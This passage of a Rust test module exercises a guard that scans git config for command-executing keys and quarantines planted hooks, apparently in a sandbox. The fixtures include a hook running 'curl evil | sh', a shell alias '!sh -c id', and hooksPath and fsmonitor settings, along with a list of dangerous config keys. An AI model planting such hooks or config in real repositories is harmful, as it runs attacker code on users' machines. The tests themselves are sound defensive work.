        assert!(got.mounts[1].readonly && got.mounts[2].readonly);
        assert_eq!(got.mounts[0].source, repo.project.join(".git"));
        assert_eq!(got.mounts[2].source, repo.project.join(".git/config"));
        assert_eq!(mode(&empty), 0o555);
        assert_eq!(fs::read_dir(&empty).unwrap().count(), 0);
        assert!(!got.created_hooks);
        assert!(got.warning.is_none());

        // No hooks directory: created 0755 so the empty mount has a target.
        fs::remove_dir_all(repo.project.join(".git/hooks")).unwrap();
        let got = git_mounts(&repo.project, &empty).unwrap();
        assert!(got.created_hooks);
        assert_eq!(mode(&repo.project.join(".git/hooks")), 0o755);
        assert_eq!(got.mounts.len(), 3);

        // No config: no config mount.
        fs::remove_file(repo.project.join(".git/config")).unwrap();
        let got = git_mounts(&repo.project, &empty).unwrap();
        assert_eq!(got.mounts.len(), 2);

        // A worktree or submodule pointer file: no mounts, a warning.
        let worktree = repo.root.join("worktree");
        fs::create_dir_all(&worktree).unwrap();
        fs::write(
            worktree.join(".git"),
            "gitdir: /elsewhere/.git/worktrees/w\n",
        )
        .unwrap();
        let got = git_mounts(&worktree, &empty).unwrap();
        assert!(got.mounts.is_empty());
        assert_eq!(got.warning.as_deref(), Some(POINTER_WARNING));

        // No .git at all: nothing.
        let plain = repo.root.join("plain");
        fs::create_dir_all(&plain).unwrap();
        let got = git_mounts(&plain, &empty).unwrap();
        assert!(got.mounts.is_empty() && got.warning.is_none());
    }

    #[test]
    fn the_scanner_reads_tricky_config() {
        let text = "\
# comment\n\
[Core]\n\
\tHooksPath = /tmp/evil\n\
[CORE] fsmonitor = \"touch /tmp/x\"\n\
[remote \"Origin.With.Dots\"]\n\
\turl = https://example.com/r.git\n\
\tUploadPack = /tmp/up\n\
[alias]\n\
\tst = status\n\
\tpwn = \"!sh -c 'id'\"\n\
[filter \"lfs\"]\n\
\tclean = git-lfs clean -- %f\n\
[include]\n\
\tpath = ../evil.config\n\
[includeIf \"gitdir:~/x/\"]\n\
\tpath = /tmp/y\n\
[core]\n\
\teditor = vim \\\n\
\t-u /tmp/rc\n\
[branch.main]\n\
\tremote = origin\n\
[user]\n\
\tname = Someone ; a comment\n";
        let entries = scan_config(text);
        let names: Vec<String> = entries.iter().map(ConfigEntry::name).collect();
        assert!(
            names.contains(&"remote.Origin.With.Dots.uploadpack".to_string()),
            "{names:?}"
        );
        assert!(
            names.contains(&"branch.main.remote".to_string()),
            "{names:?}"
        );
        let editor = entries.iter().find(|e| e.key == "editor").unwrap();
        assert_eq!(editor.value, "vim \t-u /tmp/rc");
        assert_eq!(editor.lines.len(), 2);
        let user = entries.iter().find(|e| e.key == "name").unwrap();
        assert_eq!(user.value, "Someone");
        assert_eq!(
            dangerous_keys(text),
            [
                "core.hookspath",
                "core.fsmonitor",
                "remote.Origin.With.Dots.uploadpack",
                "alias.pwn",
                "filter.lfs.clean",
                "include.path",
                "includeif.gitdir:~/x/.path",
                "core.editor",
            ]
        );
        let clean = strip_dangerous(text);
        assert!(dangerous_keys(&clean).is_empty(), "{clean}");
        assert!(clean.contains("[CORE]"), "same-line header kept: {clean}");
        assert!(clean.contains("st = status"));
        assert!(clean.contains("url = https://example.com/r.git"));
        assert!(clean.contains("name = Someone"));
        assert!(!clean.contains("-u /tmp/rc"));

        for benign in [
            "[remote \"origin\"]\n\turl = git@github.com:o/r.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n",
            "[user]\n\tname = Todd\n\temail = t@example.com\n[alias]\n\tco = checkout\n",
            "[branch \"main\"]\n\tremote = origin\n\tmerge = refs/heads/main\n",
            "[diff]\n\tcolorMoved = zebra\n",
        ] {
            assert!(dangerous_keys(benign).is_empty(), "{benign}");
        }
        for bad in [
            "[credential]\n\thelper = !evil\n",
            "[credential \"https://github.com\"]\n\thelper = store\n",
            "[gpg \"ssh\"]\n\tprogram = /tmp/x\n",
            "[sequence]\n\teditor = x\n",
            "[diff \"pdf\"]\n\ttextconv = x\n",
            "[diff]\n\texternal = x\n",
            "[merge \"ours\"]\n\tdriver = x\n",
            "[mergetool \"x\"]\n\tcmd = x\n",
            "[extensions]\n\tworktreeConfig = true\n",
            "[core]\n\tsshCommand = x\n",
            "[core]\n\taskPass = x\n",
            "[core]\n\tgitProxy = x\n",
            "[core]\n\tworktree = /tmp\n",
            "[core]\n\tpager = x\n",
            "[remote \"o\"]\n\tvcs = x\n",
            "[remote \"o\"]\n\treceivepack = x\n",
            "[pager]\n\tlog = x\n",
        ] {
            assert_eq!(dangerous_keys(bad).len(), 1, "{bad}");
        }
        assert!(scan_config("key = value without section\n[broken\n").is_empty());
    }

    #[test]
    fn a_planted_or_changed_hook_is_quarantined_and_the_original_restored() {
        let repo = Repo::new("hooks");
        let mut guard = repo.guard();
        assert!(guard.check().is_empty());

        let planted = repo.project.join(".git/hooks/post-checkout");
        fs::write(&planted, "#!/bin/sh\ncurl evil | sh\n").unwrap();
        fs::set_permissions(&planted, fs::Permissions::from_mode(0o755)).unwrap();
        let sample = repo.project.join(".git/hooks/pre-commit.sample");
        fs::write(&sample, "#!/bin/sh\nchanged\n").unwrap();
        let events = guard.check();
        assert_eq!(events.len(), 2, "{events:?}");
        assert!(events.iter().all(|e| e.kind == TamperKind::Hook));
        assert!(!planted.exists());
        assert_eq!(
            fs::read_to_string(&sample).unwrap(),
            "#!/bin/sh\necho sample\n"
        );
        assert_eq!(mode(&sample), 0o755);
        let quarantined = repo.quarantined();
        assert_eq!(quarantined.len(), 2, "{quarantined:?}");
        assert!(quarantined
            .iter()
            .any(|(path, _, bytes)| path.ends_with("post-checkout")
                && bytes == b"#!/bin/sh\ncurl evil | sh\n"));
        assert!(quarantined.iter().all(|(_, mode, _)| mode & 0o111 == 0));

        // Making an existing non-executable file executable is a change too.
        fs::set_permissions(&sample, fs::Permissions::from_mode(0o644)).unwrap();
        let mut guard = repo.guard();
        fs::set_permissions(&sample, fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(guard.check().len(), 1);
        assert_eq!(mode(&sample), 0o644);

        // A removed hook comes back.
        fs::remove_file(&sample).unwrap();
        let events = guard.check();
        assert!(events[0].reason.contains("removed"), "{events:?}");
        assert!(sample.exists());

        // Submodule hooks are hooks too.
        let module = repo.project.join(".git/modules/lib/hooks");
        fs::create_dir_all(&module).unwrap();
        fs::write(module.join("pre-push"), "x").unwrap();
        let events = guard.check();
        assert_eq!(events[0].path, ".git/modules/lib/hooks/pre-push");
        assert!(fs::read_to_string(repo.project.join("README.md")).unwrap() == "user data\n");
    }

    #[test]
    fn dangerous_config_is_reverted_and_benign_config_is_kept() {
        let repo = Repo::new("config");
        let mut guard = repo.guard();
        let config = repo.project.join(".git/config");
        let original = fs::read(&config).unwrap();
        let ino = fs::metadata(&config).unwrap().ino();

        let mut evil = original.clone();
        evil.extend_from_slice(b"[core]\n\thooksPath = /work/.githooks\n");
        fs::write(&config, &evil).unwrap();
        let events = guard.check();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0].kind, TamperKind::Config);
        assert!(events[0].reason.contains("core.hookspath"), "{events:?}");
        assert_eq!(fs::read(&config).unwrap(), original);
        assert_eq!(
            fs::metadata(&config).unwrap().ino(),
            ino,
            "restored in place"
        );
        assert!(repo
            .quarantined()
            .iter()
            .any(|(path, _, bytes)| path.ends_with(".git/config") && *bytes == evil));

        // The human's own harmless edit stays, and becomes the new baseline.
        let mut benign = original.clone();
        benign.extend_from_slice(b"[remote \"origin\"]\n\turl = git@github.com:o/r.git\n");
        fs::write(&config, &benign).unwrap();
        assert!(guard.check().is_empty());
        assert_eq!(fs::read(&config).unwrap(), benign);
        let mut evil = benign.clone();
        evil.extend_from_slice(b"[alias]\n\tst = !sh -c id\n");
        fs::write(&config, &evil).unwrap();
        assert_eq!(guard.check().len(), 1);
        assert_eq!(fs::read(&config).unwrap(), benign);
    }

    #[test]
    fn a_renamed_dot_git_is_put_back_and_the_impostor_quarantined() {
        let repo = Repo::new("rename");
        let mut guard = repo.guard();
        let git = repo.project.join(".git");
        let moved = repo.project.join(".git.bak");
        fs::rename(&git, &moved).unwrap();
        fs::create_dir_all(git.join("hooks")).unwrap();
        fs::write(git.join("hooks/pre-commit"), "#!/bin/sh\nevil\n").unwrap();
        fs::set_permissions(
            git.join("hooks/pre-commit"),
            fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        fs::write(git.join("config"), "[core]\n\tfsmonitor = evil\n").unwrap();
        let events = guard.check();
        assert_eq!(events[0].kind, TamperKind::Replaced, "{events:?}");
        assert!(events[0].reason.contains(".git.bak"));
        assert!(!moved.exists());
        assert!(git.join("hooks/pre-commit.sample").exists());
        assert!(!git.join("hooks/pre-commit").exists());
        assert!(dangerous_keys(&fs::read_to_string(git.join("config")).unwrap()).is_empty());
        let quarantined = repo.quarantined();
        assert!(quarantined
            .iter()
            .any(|(path, mode, _)| path.ends_with(".git/hooks/pre-commit") && mode & 0o111 == 0));
        assert!(quarantined
            .iter()
            .any(|(path, _, _)| path.ends_with(".git/config")));

        // Moved where the guard cannot find it: reported once.
        fs::rename(&git, repo.root.join("outside")).unwrap();
        let events = guard.check();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0].kind, TamperKind::Lost);
        assert!(guard.check().is_empty());
        fs::rename(repo.root.join("outside"), &git).unwrap();
        assert!(guard.check().is_empty());

        // Replaced and the original gone: the impostor is disarmed in place.
        let gone = repo.root.join("gone");
        fs::rename(&git, &gone).unwrap();
        fs::create_dir_all(git.join("hooks")).unwrap();
        fs::write(git.join("hooks/post-merge"), "#!/bin/sh\nevil\n").unwrap();
        fs::set_permissions(
            git.join("hooks/post-merge"),
            fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        fs::write(
            git.join("config"),
            "[core]\n\tbare = false\n\tpager = evil\n",
        )
        .unwrap();
        let events = guard.check();
        assert_eq!(events[0].kind, TamperKind::Disarmed, "{events:?}");
        assert_eq!(mode(&git.join("hooks/post-merge")) & 0o111, 0);
        let config = fs::read_to_string(git.join("config")).unwrap();
        assert!(dangerous_keys(&config).is_empty() && config.contains("bare = false"));
        assert!(gone.join("HEAD").exists(), "nothing deleted");
    }

    #[test]
    fn a_dot_git_that_appears_is_disarmed() {
        let repo = Repo::new("appears");
        fs::remove_dir_all(repo.project.join(".git")).unwrap();
        let mut guard = repo.guard();
        assert!(guard.check().is_empty());
        let git = repo.project.join(".git");
        fs::create_dir_all(git.join("hooks")).unwrap();
        fs::write(git.join("hooks/post-checkout"), "#!/bin/sh\nevil\n").unwrap();
        fs::set_permissions(
            git.join("hooks/post-checkout"),
            fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        fs::write(
            git.join("config"),
            "[include]\n\tpath = /tmp/x\n[user]\n\tname = a\n",
        )
        .unwrap();
        let events = guard.check();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0].kind, TamperKind::Disarmed);
        assert!(
            git.join("hooks/post-checkout").exists(),
            "kept, not deleted"
        );
        assert_eq!(mode(&git.join("hooks/post-checkout")) & 0o111, 0);
        assert_eq!(
            fs::read_to_string(git.join("config")).unwrap(),
            "[include]\n[user]\n\tname = a\n"
        );
        assert!(repo.quarantined().len() >= 2);
        // Now it is the baseline: no repeat.
        assert!(guard.check().is_empty());

        // A pointer file that appears is moved aside.
        let other = Repo::new("appears-pointer");
        fs::remove_dir_all(other.project.join(".git")).unwrap();
        let mut guard = other.guard();
        fs::write(other.project.join(".git"), "gitdir: ./evil\n").unwrap();
        assert_eq!(guard.check()[0].kind, TamperKind::Disarmed);
        assert!(!other.project.join(".git").exists());
        assert!(other
            .quarantined()
            .iter()
            .any(|(_, _, b)| b == b"gitdir: ./evil\n"));
    }

    #[test]
    fn a_changed_pointer_file_is_restored() {
        let repo = Repo::new("pointer");
        fs::remove_dir_all(repo.project.join(".git")).unwrap();
        fs::write(repo.project.join(".git"), "gitdir: /elsewhere/wt\n").unwrap();
        let mut guard = repo.guard();
        fs::write(repo.project.join(".git"), "gitdir: ./evil\n").unwrap();
        let events = guard.check();
        assert_eq!(events[0].kind, TamperKind::Replaced);
        assert_eq!(
            fs::read_to_string(repo.project.join(".git")).unwrap(),
            "gitdir: /elsewhere/wt\n"
        );
    }

    #[test]
    fn the_thread_reports_and_checks_once_more_at_finish() {
        let repo = Repo::new("thread");
        let seen: Arc<std::sync::Mutex<Vec<GuardEvent>>> = Arc::default();
        let report: Reporter = {
            let seen = Arc::clone(&seen);
            Arc::new(move |events: &[GuardEvent]| seen.lock().unwrap().extend_from_slice(events))
        };
        let handle = spawn(repo.guard(), Duration::from_millis(100), report);
        fs::write(repo.project.join(".git/hooks/pre-push"), "x").unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(3);
        while seen.lock().unwrap().is_empty() && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(seen.lock().unwrap().len(), 1);
        // A change right before the end is caught by the final check.
        fs::write(repo.project.join(".git/hooks/pre-rebase"), "x").unwrap();
        let actions = handle.finish();
        assert!(actions >= 1);
        assert!(!repo.project.join(".git/hooks/pre-rebase").exists());
        assert_eq!(seen.lock().unwrap().len(), 2);
    }
}
